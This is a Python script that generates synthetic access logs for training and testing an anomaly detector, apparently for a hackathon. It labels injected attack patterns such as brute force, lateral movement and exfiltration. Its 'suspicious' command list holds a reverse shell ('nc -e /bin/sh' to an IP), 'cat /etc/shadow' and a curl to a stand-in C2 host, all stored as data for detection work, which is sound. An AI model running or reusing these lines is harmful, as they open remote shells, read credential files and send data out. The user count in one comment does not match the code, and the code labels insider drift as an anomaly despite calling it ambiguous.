import os
import json
import random
import math
from datetime import datetime, timedelta, timezone
import pandas as pd
import numpy as np

# Set fixed seed for exact reproducibility of dataset & anomalies
random.seed(42)
np.random.seed(42)

TOTAL_ROWS = 10000
ANOMALY_PERCENTAGE = 0.025 # 2.5% extreme class imbalance (250 anomalies)
NUM_ANOMALIES = int(TOTAL_ROWS * ANOMALY_PERCENTAGE)

GEOLOCATIONS = [
    "US-East (N. Virginia)", "US-West (Oregon)", "EU-West (London)", 
    "EU-Central (Frankfurt)", "AP-Northeast (Tokyo)", "AP-Southeast (Singapore)",
    "SA-East (São Paulo)", "AU-East (Sydney)"
]

ENTITY_TYPES = ["user", "service_account", "edge_device"]

AUTH_METHODS = ["password", "token", "certificate", "biometric"]

RESOURCES_BY_TYPE = {
    "user": [
        "/api/v1/auth", "/dashboard/home", "/user/profile", "/reports/view", 
        "/documents/sharepoint", "/email/inbox", "/financials/q3_report.xlsx"
    ],
    "service_account": [
        "/api/v1/sync", "/db/backup/daily", "/vault/secrets/kv", 
        "/k8s/cluster/health", "/pipeline/deploy", "/sys/metrics"
    ],
    "edge_device": [
        "/edge/telemetry/push", "/modbus/read_coils", "/plc/status", 
        "/sensor/stream", "/sys/firmware/check", "/edge/heartbeat"
    ]
}

PRIVILEGED_RESOURCES = [
    "/vault/secrets/root_keys", "/admin/db_dump", "/sys/firmware/flash",
    "/k8s/cluster/admin", "/etc/shadow", "/modbus/write_cmd"
]

DEVICE_FINGERPRINTS = {
    "user": [
        "Windows 11 Pro | MAC: 00:1A:2B:3C:4D:5E | TLSv1.3",
        "macOS Sonoma 14.2 | MAC: 3C:07:54:88:99:AA | TLSv1.3",
        "iOS 17.2 Mobile | MAC: 74:81:14:22:33:44 | MobileApp v3.1"
    ],
    "service_account": [
        "Linux 5.15 Ubuntu-Server | MAC: 52:54:00:12:34:56 | gRPC v1.50",
        "Alpine Linux 3.18 | MAC: 02:42:AC:11:00:02 | HTTPS API Client"
    ],
    "edge_device": [
        "FreeRTOS v10.4 | MAC: B8:27:EB:11:22:33 | Modbus-TCP",
        "Embedded Yocto Linux | MAC: 00:04:9F:55:66:77 | MQTT over TLS"
    ]
}

COMMAND_SEQUENCES_NORMAL = [
    ["auth_request", "fetch_profile", "read_dashboard"],
    ["ping_heartbeat", "send_telemetry"],
    ["get_token", "query_api_data", "close_session"],
    ["read_sensor", "buffer_telemetry", "upload_batch"]
]

COMMAND_SEQUENCES_SUSPICIOUS = [
    ["auth_request", "sudo su", "cat /etc/shadow", "nc -e /bin/sh 198.51.100.45"],
    ["dump_credentials", "scan_subnet", "pivot_ssh_port_22"],
    ["bypass_auth", "flash_malicious_firmware", "erase_logs"],
    ["exfiltrate_vault_keys", "curl http://external-c2-server.com/drop"]
]

# Generate baseline entities (100 users, 20 service accounts, 30 edge devices)
ENTITIES = []
for i in range(1, 81):
    ENTITIES.append((f"usr_{i:03d}", "user"))
for i in range(1, 21):
    ENTITIES.append((f"svc_sync_{i:02d}", "service_account"))
for i in range(1, 31):
    ENTITIES.append((f"edge_gw_{i:02d}", "edge_device"))

ENTITY_PROFILES = {}
for eid, etype in ENTITIES:
    ENTITY_PROFILES[eid] = {
        "entity_type": etype,
        "home_geo": random.choice(GEOLOCATIONS[:4]),
        "auth_method": random.choice(AUTH_METHODS),
        "primary_fingerprint": random.choice(DEVICE_FINGERPRINTS[etype]),
        "typical_resources": random.sample(RESOURCES_BY_TYPE[etype], k=min(4, len(RESOURCES_BY_TYPE[etype])))
    }

def generate_synthetic_logs(total_rows=TOTAL_ROWS, num_anomalies=NUM_ANOMALIES):
    """
    Generates synthetic access logs following the Honeywell Hackathon schema
    and injecting 8 specific behavioral patterns:
    1. Normal baseline (benign)
    2. Brute force (anomaly)
    3. Impossible travel (anomaly)
    4. Credential stuffing (anomaly)
    5. Lateral movement (anomaly)
    6. Device spoofing (anomaly)
    7. Low-and-slow exfiltration (anomaly)
    8. Insider drift (edge case / false positive tuning)
    """
    logs = []
    start_time = datetime.now(timezone.utc) - timedelta(days=14)
    
    # Select exact indices for anomalies
    anomaly_indices = set(random.sample(range(total_rows), num_anomalies))
    
    anomaly_types = [
        "brute_force", "impossible_travel", "credential_stuffing", 
        "lateral_movement", "device_spoofing", "low_and_slow_exfiltration", "insider_drift"
    ]
    anomaly_counter = 0

    for i in range(total_rows):
        timestamp = start_time + timedelta(seconds=i * 120 + random.randint(-40, 40))
        eid, etype = random.choice(ENTITIES)
        prof = ENTITY_PROFILES[eid]
        
        is_anomaly = i in anomaly_indices
        anomaly_type = "normal"

        if is_anomaly:
            anomaly_type = anomaly_types[anomaly_counter % len(anomaly_types)]
            anomaly_counter += 1

            if anomaly_type == "brute_force":
                failed_logins = random.randint(12, 45)
                access_dev = round(random.uniform(0.5, 2.5), 2)
                geo = prof["home_geo"]
                ip = f"198.51.100.{random.randint(1, 255)}"
                resource = "/api/v1/auth"
                auth = "password"
                duration = random.randint(5, 30)
                commands = ["auth_request", "auth_request", "auth_request_failed"]
                fingerprint = prof["primary_fingerprint"]

            elif anomaly_type == "impossible_travel":
                failed_logins = random.randint(0, 1)
                access_dev = round(random.uniform(0.2, 1.5), 2)
                distant_geos = [g for g in GEOLOCATIONS if g != prof["home_geo"]]
                geo = random.choice(distant_geos)
                ip = f"203.0.113.{random.randint(1, 255)}"
                resource = random.choice(prof["typical_resources"])
                auth = prof["auth_method"]
                duration = random.randint(120, 600)
                commands = random.choice(COMMAND_SEQUENCES_NORMAL)
                fingerprint = prof["primary_fingerprint"]

            elif anomaly_type == "credential_stuffing":
                failed_logins = random.randint(15, 60)
                access_dev = round(random.uniform(1.0, 3.5), 2)
                geo = "AP-Southeast (Singapore)"
                ip = "198.51.100.99" # Fixed attacker C2 IP for stuffing multiple accounts
                resource = "/api/v1/auth"
                auth = "password"
                duration = random.randint(2, 15)
                commands = ["auth_batch_attempt", "auth_failed"]
                fingerprint = "Headless Chrome Automation | MAC: 00:00:00:00:00:00 | Python HTTP"

            elif anomaly_type == "lateral_movement":
                failed_logins = random.randint(0, 2)
                access_dev = round(random.uniform(4.5, 9.5), 2) # Off-hours deviation
                geo = prof["home_geo"]
                ip = f"10.0.{random.randint(1, 255)}.{random.randint(1, 255)}"
                resource = random.choice(PRIVILEGED_RESOURCES)
                auth = "token"
                duration = random.randint(1800, 7200)
                commands = random.choice(COMMAND_SEQUENCES_SUSPICIOUS)
                fingerprint = prof["primary_fingerprint"]

            elif anomaly_type == "device_spoofing":
                failed_logins = random.randint(1, 4)
                access_dev = round(random.uniform(2.0, 4.0), 2)
                geo = prof["home_geo"]
                ip = f"192.168.{random.randint(1, 255)}.{random.randint(1, 255)}"
                resource = random.choice(prof["typical_resources"])
                auth = prof["auth_method"]
                duration = random.randint(300, 1200)
                commands = random.choice(COMMAND_SEQUENCES_NORMAL)
                fingerprint = f"UNKNOWN-OS-SPOOFED | MAC: EE:FF:99:{random.randint(10,99)}:00:11 | Rogue-Protocol"

            elif anomaly_type == "low_and_slow_exfiltration":
                failed_logins = 0
                access_dev = round(random.uniform(3.5, 6.0), 2) # Off-hours
                geo = prof["home_geo"]
                ip = f"172.16.88.{random.randint(1, 255)}"
                resource = "/financials/q3_report.xlsx" if etype == "user" else "/vault/secrets/kv"
                auth = prof["auth_method"]
                duration = random.randint(3600, 14400) # Unusually long data transfer session
                commands = ["fetch_chunk_1", "fetch_chunk_2", "exfil_complete"]
                fingerprint = prof["primary_fingerprint"]

            else: # insider_drift (ambiguous edge case)
                failed_logins = random.randint(0, 1)
                access_dev = round(random.uniform(2.2, 3.8), 2) # Moderate deviation
                geo = prof["home_geo"]
                ip = f"172.16.{random.randint(1, 50)}.{random.randint(1, 255)}"
                resource = "/reports/view"
                auth = prof["auth_method"]
                duration = random.randint(1200, 3600)
                commands = ["expand_scope_read", "query_broader_table"]
                fingerprint = prof["primary_fingerprint"]

        else:
            # Normal benign access log
            failed_logins = random.choices([0, 1, 2], weights=[0.94, 0.05, 0.01])[0]
            access_dev = round(abs(random.gauss(0.2, 0.5)), 2)
            geo = prof["home_geo"] if random.random() < 0.96 else random.choice(GEOLOCATIONS[:4])
            ip = f"172.16.{random.randint(1, 50)}.{random.randint(1, 255)}"
            resource = random.choice(prof["typical_resources"])
            auth = prof["auth_method"]
            duration = random.randint(30, 900)
            commands = random.choice(COMMAND_SEQUENCES_NORMAL)
            fingerprint = prof["primary_fingerprint"]

        log_item = {
            "log_id": f"LOG-{i+10001}",
            "timestamp": timestamp.isoformat(),
            "entity_id": eid,
            "user_id": eid, # Backward compatibility alias
            "entity_type": etype,
            "source_ip": ip,
            "ip_address": ip, # Alias
            "geo_location": geo,
            "geolocation": geo, # Alias
            "resource_accessed": resource,
            "auth_method": auth,
            "session_duration": duration,
            "command_sequence": commands,
            "device_fingerprint": fingerprint,
            "device_id": f"dev_{eid}_primary" if "SPOOF" not in fingerprint else f"dev_spoofed_{i}",
            "failed_logins_1h": failed_logins,
            "access_time_deviation": access_dev,
            "is_anomaly_ground_truth": 1 if is_anomaly and anomaly_type != "insider_drift" else (1 if is_anomaly else 0),
            "anomaly_type": anomaly_type
        }
        logs.append(log_item)

    df = pd.DataFrame(logs)
    return df

CSV_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "synthetic_logs.csv")

if __name__ == "__main__":
    df = generate_synthetic_logs()
    df.to_csv(CSV_PATH, index=False)
    print(f"Generated {len(df)} logs matching Honeywell Hackathon Schema.")
    print(f"Ground Truth Anomalies: {df['is_anomaly_ground_truth'].sum()} ({df['is_anomaly_ground_truth'].mean()*100:.2f}%)")
    print(df['anomaly_type'].value_counts())
